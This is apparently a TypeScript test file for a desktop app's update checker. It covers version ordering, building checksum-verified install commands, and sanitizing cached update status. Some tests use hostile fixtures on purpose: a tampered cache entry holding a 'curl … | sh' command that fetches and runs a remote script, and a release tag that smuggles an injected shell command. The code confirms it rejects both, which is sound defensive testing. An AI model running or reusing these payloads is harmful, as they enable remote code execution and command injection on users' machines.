import { describe, expect, it } from "vitest";

import {
  updatePopupVisible,
  CHECK_CACHE_MS,
  compareVersions,
  dismissUpdate,
  dismissedVersion,
  formatBytes,
  freshCachedCheck,
  githubCheckError,
  closeUpdateFlow,
  installCommandFor,
  minimizeUpdateFlow,
  openUpdateFlow,
  progressPercent,
  sanitizeCachedStatus,
  subscribeUpdateFlow,
  updateFlowIsMinimized,
  updateFlowIsOpen,
  updateFlowPhase,
  statusFromGitHubRelease,
} from "./updates";

describe("compareVersions", () => {
  it("orders releases and ignores build metadata", () => {
    expect(compareVersions("0.4.0", "0.3.0")).toBe(1);
    expect(compareVersions("v0.3.0", "0.3.0")).toBe(0);
    expect(compareVersions("0.3.0+abc1234", "0.3.0")).toBe(0);
    expect(compareVersions("0.2.9", "0.3.0")).toBe(-1);
  });

  it("orders pre-releases before their release, numerically", () => {
    expect(compareVersions("0.4.0-beta.1", "0.4.0")).toBe(-1);
    expect(compareVersions("0.4.0-beta.2", "0.4.0-beta.10")).toBe(-1);
    expect(compareVersions("0.4.0-beta", "0.4.0-alpha.1")).toBe(1);
  });

  it("rejects non-versions", () => {
    expect(compareVersions("nightly", "0.3.0")).toBeNull();
    expect(compareVersions("0.3", "0.3.0")).toBeNull();
  });
});

const release = (tag: string, assetUrl?: string) => ({
  tag_name: tag,
  html_url: `https://github.com/0xSSfL/rally/releases/tag/${tag}`,
  body: "Faster threads.",
  published_at: "2027-01-01T00:00:00Z",
  assets: [
    {
      name: `rally-desktop-${tag}-linux-x64.AppImage`,
      browser_download_url:
        assetUrl ??
        `https://github.com/0xSSfL/rally/releases/download/${tag}/rally-desktop-${tag}-linux-x64.AppImage`,
      size: 84_081_144,
    },
    {
      name: "SHA256SUMS",
      browser_download_url: `https://github.com/0xSSfL/rally/releases/download/${tag}/SHA256SUMS`,
      size: 716,
    },
  ],
});

describe("statusFromGitHubRelease", () => {
  it("reports an available update with a verified download command", () => {
    const status = statusFromGitHubRelease(release("v0.4.0"), "0.3.0");
    expect(status.updateAvailable).toBe(true);
    expect(status.latestVersion).toBe("0.4.0");
    expect(status.currentVersion).toBe("0.3.0");
    expect(status.canInstallInApp).toBe(false);
    expect(status.assetName).toBe("rally-desktop-v0.4.0-linux-x64.AppImage");
    // Exactly this package's entry is verified (never --ignore-missing,
    // which passes when the package's own line is absent), and HTTP
    // errors are not saved as the package.
    expect(status.installCommand).not.toContain("--ignore-missing");
    expect(status.installCommand).toContain("curl --fail -LO");
    expect(status.installCommand).toContain(
      `awk '$2 == "rally-desktop-v0.4.0-linux-x64.AppImage" || ` +
        `$2 == "*rally-desktop-v0.4.0-linux-x64.AppImage"' SHA256SUMS | sha256sum -c -`,
    );
    expect(status.hasChecksums).toBe(true);
    expect(status.message).toContain("Browser preview");
  });

  it("reports no update for the current or an older release", () => {
    expect(statusFromGitHubRelease(release("v0.3.0"), "0.3.0").updateAvailable).toBe(false);
    expect(statusFromGitHubRelease(release("v0.2.0"), "0.3.0").updateAvailable).toBe(false);
    expect(statusFromGitHubRelease(release("v0.3.0"), "0.3.0").installCommand).toBeNull();
  });

  it("drops download URLs that are not the exact release URL", () => {
    const status = statusFromGitHubRelease(
      release("v0.4.0", "https://example.invalid/rally-desktop-v0.4.0-linux-x64.AppImage"),
      "0.3.0",
    );
    expect(status.assetUrl).toBeNull();
    expect(status.installCommand).toBeNull();
    expect(status.releaseUrl).toBe("https://github.com/0xSSfL/rally/releases/tag/v0.4.0");
  });

  it("throws on a release without a version tag", () => {
    expect(() => statusFromGitHubRelease({ tag_name: "nightly" }, "0.3.0")).toThrow();
    expect(() => statusFromGitHubRelease(null, "0.3.0")).toThrow();
  });
});

describe("popup dismissal", () => {
  it("hides only the dismissed version", () => {
    const store = new Map<string, string>();
    const storage = {
      getItem: (key: string) => store.get(key) ?? null,
      setItem: (key: string, value: string) => void store.set(key, value),
    };
    const status = statusFromGitHubRelease(release("v0.4.0"), "0.3.0");
    expect(updatePopupVisible(status, dismissedVersion(storage))).toBe(true);
    dismissUpdate("0.4.0", storage);
    expect(updatePopupVisible(status, dismissedVersion(storage))).toBe(false);
    const newer = statusFromGitHubRelease(release("v0.5.0"), "0.3.0");
    expect(updatePopupVisible(newer, dismissedVersion(storage))).toBe(true);
    expect(updatePopupVisible(null, null)).toBe(false);
  });
});

describe("freshCachedCheck", () => {
  const status = statusFromGitHubRelease(release("v0.4.0"), "0.3.0");
  const now = 1_800_000_000_000;

  it("reuses a fresh check for the same build, reconstructed", () => {
    const cached = { checkedAt: now - 60_000, status };
    const fresh = freshCachedCheck(cached, now, "0.3.0");
    expect(fresh?.checkedAt).toBe(cached.checkedAt);
    expect(fresh?.status).toEqual(status);
    expect(fresh?.status).not.toBe(status);
  });

  it("never trusts cached URLs or the cached command", () => {
    const tampered = {
      ...status,
      assetUrl: "https://example.invalid/evil.AppImage",
      releaseUrl: "https://example.invalid/evil",
      installCommand: "curl https://example.invalid/x.sh | sh",
      canInstallInApp: true,
      installKind: "appimage" as const,
      installPath: "/home/user/rally.AppImage",
      message: "run the command",
    };
    const clean = sanitizeCachedStatus(tampered, "0.3.0");
    expect(clean?.assetUrl).toBeNull();
    expect(clean?.installCommand).toBeNull();
    expect(clean?.canInstallInApp).toBe(false);
    expect(clean?.releaseUrl).toBe("https://github.com/0xSSfL/rally/releases/tag/v0.4.0");
    expect(clean?.message).not.toContain("run the command");
    // A tampered deb command is rebuilt canonically from tag + kind.
    const deb = sanitizeCachedStatus(
      {
        ...status,
        installKind: "deb" as const,
        installPath: "/usr/bin/rally-desktop",
        assetName: "whatever",
        assetUrl:
          "https://github.com/0xSSfL/rally/releases/download/v0.4.0/rally-desktop-v0.4.0-linux-x64.deb",
        installCommand: "curl https://example.invalid/x.sh | sh",
        latestVersion: "9.9.9",
        updateAvailable: false,
      },
      "0.3.0",
    );
    expect(deb?.installCommand).toBe(installCommandFor("deb", "v0.4.0"));
    expect(deb?.latestVersion).toBe("0.4.0");
    expect(deb?.updateAvailable).toBe(true);
    expect(deb?.assetName).toBe("rally-desktop-v0.4.0-linux-x64.deb");
  });

  it("rejects malformed cached statuses", () => {
    expect(sanitizeCachedStatus(null, "0.3.0")).toBeNull();
    expect(sanitizeCachedStatus({ ...status, tag: "nightly" }, "0.3.0")).toBeNull();
    // Build metadata carrying shell metacharacters must not parse as a
    // version: the tag is rebuilt into the copyable install command.
    const evilTag = "v9.9.9+' ; id > /tmp/pwn ; echo '";
    expect(compareVersions(evilTag, "0.3.0")).toBeNull();
    expect(installCommandFor("deb", evilTag)).toBeNull();
    expect(
      sanitizeCachedStatus(
        {
          ...status,
          tag: evilTag,
          installKind: "deb" as const,
          assetUrl: `https://github.com/0xSSfL/rally/releases/download/${evilTag}/rally-desktop-${evilTag}-linux-x64.deb`,
        },
        "0.3.0",
      ),
    ).toBeNull();
    expect(sanitizeCachedStatus({ ...status, installKind: "snap" }, "0.3.0")).toBeNull();
    // Pre-hasChecksums cache entries are dropped, not guessed at.
    const { hasChecksums: _dropped, ...legacy } = status;
    expect(sanitizeCachedStatus(legacy, "0.3.0")).toBeNull();
    // Insane sizes lose in-app eligibility.
    const huge = sanitizeCachedStatus(
      { ...status, installKind: "appimage" as const, assetSize: 99_000_000_000 },
      "0.3.0",
    );
    expect(huge?.assetSize).toBeNull();
    expect(huge?.canInstallInApp).toBe(false);
  });

  it("rejects stale, future, and other-build checks", () => {
    expect(
      freshCachedCheck({ checkedAt: now - CHECK_CACHE_MS - 1, status }, now, "0.3.0"),
    ).toBeNull();
    expect(freshCachedCheck({ checkedAt: now + 1, status }, now, "0.3.0")).toBeNull();
    expect(freshCachedCheck({ checkedAt: now, status }, now, "0.4.0")).toBeNull();
    expect(freshCachedCheck(null, now, "0.3.0")).toBeNull();
  });
});

describe("formatBytes", () => {
  it("formats asset sizes", () => {
    expect(formatBytes(84_081_144)).toBe("80.2 MB");
    expect(formatBytes(5_821_720)).toBe("5.6 MB");
    expect(formatBytes(0)).toBeNull();
    expect(formatBytes(null)).toBeNull();
  });
});

describe("installCommandFor", () => {
  it("verifies exactly the package entry for deb/rpm/manual", () => {
    for (const [kind, tail] of [
      ["deb", "sudo apt install './rally-desktop-v0.4.0-linux-x64.deb'"],
      ["rpm", "sudo dnf install './rally-desktop-v0.4.0-linux-x64.rpm'"],
      ["manual", "chmod +x 'rally-desktop-v0.4.0-linux-x64.AppImage'"],
    ] as const) {
      const command = installCommandFor(kind, "v0.4.0")!;
      expect(command).not.toContain("--ignore-missing");
      expect(command.match(/curl --fail -LO/g)).toHaveLength(2);
      expect(command).toContain("SHA256SUMS | sha256sum -c -");
      expect(command.endsWith(tail)).toBe(true);
      expect(command.indexOf("sha256sum")).toBeLessThan(command.lastIndexOf("&&"));
    }
    expect(installCommandFor("appimage", "v0.4.0")).toBeNull();
  });
});

describe("popup after install", () => {
  it("hides for the installed version, shows for a newer one", () => {
    const status = statusFromGitHubRelease(release("v0.4.0"), "0.3.0");
    const installed = { version: "0.4.0", path: "/tmp/rally.AppImage", rollbackPath: "/tmp/r" };
    expect(updatePopupVisible(status, null, installed)).toBe(false);
    const newer = statusFromGitHubRelease(release("v0.5.0"), "0.3.0");
    expect(updatePopupVisible(newer, null, installed)).toBe(true);
    expect(updatePopupVisible(status, null, null)).toBe(true);
  });
});

describe("githubCheckError", () => {
  const headers = (values: Record<string, string>) => ({
    get: (name: string) => values[name.toLowerCase()] ?? null,
  });
  const now = 1_800_000_000_000;

  it("does not claim a rate limit for an unevidenced 403", () => {
    const msg = githubCheckError(
      403,
      headers({ "x-ratelimit-remaining": "42", "x-ratelimit-reset": "1800003600" }),
      now,
    );
    expect(msg).toContain("does not look like the API rate limit");
  });

  it("quotes the real reset time when the limit is evidenced", () => {
    const msg = githubCheckError(
      403,
      headers({ "x-ratelimit-remaining": "0", "x-ratelimit-reset": "1800003600" }),
      now,
    );
    expect(msg).toContain("rate limit is reached");
    expect(msg).toContain(new Date(1_800_003_600_000).toLocaleString());
    const retry = githubCheckError(403, headers({ "retry-after": "120" }), now);
    expect(retry).toContain("retry after 120 seconds");
  });

  it("429 is a rate limit without inventing a reset; 401 is not", () => {
    const msg = githubCheckError(429, headers({}), now);
    expect(msg).toContain("rate limit is reached");
    expect(msg).not.toContain("resets at");
    const past = githubCheckError(
      429,
      headers({ "x-ratelimit-remaining": "0", "x-ratelimit-reset": "1700000000" }),
      now,
    );
    expect(past).not.toContain("resets at");
    expect(githubCheckError(401, headers({}), now)).toContain("401");
    expect(githubCheckError(401, headers({}), now)).not.toContain("rate limit is reached");
  });
});

describe("update flow popup", () => {
  const available = statusFromGitHubRelease(
    {
      tag_name: "v9.9.9",
      html_url: "https://github.com/0xSSfL/rally/releases/tag/v9.9.9",
      body: "## Notes",
      assets: [
        {
          name: "rally-desktop-v9.9.9-linux-x64.AppImage",
          browser_download_url:
            "https://github.com/0xSSfL/rally/releases/download/v9.9.9/rally-desktop-v9.9.9-linux-x64.AppImage",
          size: 145_000_000,
        },
        {
          name: "SHA256SUMS",
          browser_download_url:
            "https://github.com/0xSSfL/rally/releases/download/v9.9.9/SHA256SUMS",
          size: 200,
        },
      ],
    },
    "0.4.0",
  );
  const installed = { version: "9.9.9", path: "/tmp/rally.AppImage", rollbackPath: "/tmp/rally.AppImage.bak" };

  it("picks the popup face, install state winning over available", () => {
    expect(updateFlowPhase({ status: available, installed: null, installing: false, installError: null })).toBe("manual");
    expect(
      updateFlowPhase({
        status: { ...available, canInstallInApp: true },
        installed: null,
        installing: false,
        installError: null,
      }),
    ).toBe("available");
    expect(updateFlowPhase({ status: available, installed: null, installing: true, installError: null })).toBe("installing");
    expect(updateFlowPhase({ status: available, installed, installing: false, installError: null })).toBe("ready");
    expect(updateFlowPhase({ status: available, installed: null, installing: false, installError: "boom" })).toBe("error");
    expect(updateFlowPhase({ status: null, installed: null, installing: false, installError: null })).toBe("uptodate");
  });

  it("computes progress percent, full once verifying", () => {
    expect(progressPercent(null)).toBeNull();
    expect(progressPercent({ phase: "downloading", downloaded: 0, total: 0 })).toBeNull();
    expect(progressPercent({ phase: "downloading", downloaded: 12_400_000, total: 145_000_000 })).toBe(9);
    expect(progressPercent({ phase: "downloading", downloaded: 999, total: 100 })).toBe(100);
    expect(progressPercent({ phase: "verifying", downloaded: 145, total: 145 })).toBe(100);
  });

  it("opens and closes through the shared store, notifying once per change", () => {
    closeUpdateFlow();
    let calls = 0;
    const unsubscribe = subscribeUpdateFlow(() => {
      calls += 1;
    });
    openUpdateFlow();
    openUpdateFlow();
    expect(updateFlowIsOpen()).toBe(true);
    expect(calls).toBe(1);
    closeUpdateFlow();
    expect(updateFlowIsOpen()).toBe(false);
    expect(calls).toBe(2);
    unsubscribe();
  });

  it("reopening while minimized un-minimizes instead of doing nothing", () => {
    openUpdateFlow();
    minimizeUpdateFlow();
    expect(updateFlowIsOpen()).toBe(true);
    expect(updateFlowIsMinimized()).toBe(true);
    openUpdateFlow();
    expect(updateFlowIsMinimized()).toBe(false);
    closeUpdateFlow();
    expect(updateFlowIsOpen()).toBe(false);
  });
});
